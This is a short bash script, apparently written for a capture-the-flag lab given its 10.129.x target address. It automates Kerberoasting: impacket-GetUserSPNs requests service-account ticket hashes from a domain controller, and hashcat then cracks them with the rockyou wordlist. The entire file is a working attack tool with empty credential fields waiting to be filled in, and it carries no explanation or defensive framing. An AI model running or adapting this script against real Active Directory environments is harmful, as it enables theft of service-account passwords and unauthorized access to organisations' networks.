#!/bin/bash

DOMAIN=""
USERNAME=""
PASSWORD=""
DC_IP="10.129.107.21"
OUTPUT_FILE="hash.txt"
DEFAULT_WORDLIST="/usr/share/wordlists/rockyou.txt"

request_spn() {

impacket-GetUserSPNs "$DOMAIN"/"$USERNAME":"$PASSWORD" -request -outputfile "$OUTPUT_FILE"

}

crack_hash() {

	hashcat -m 13100 "$OUTPUT_FILE" "$DEFAULT_WORDLIST"

}

main() {
	request_spn
	crack_hash
}

main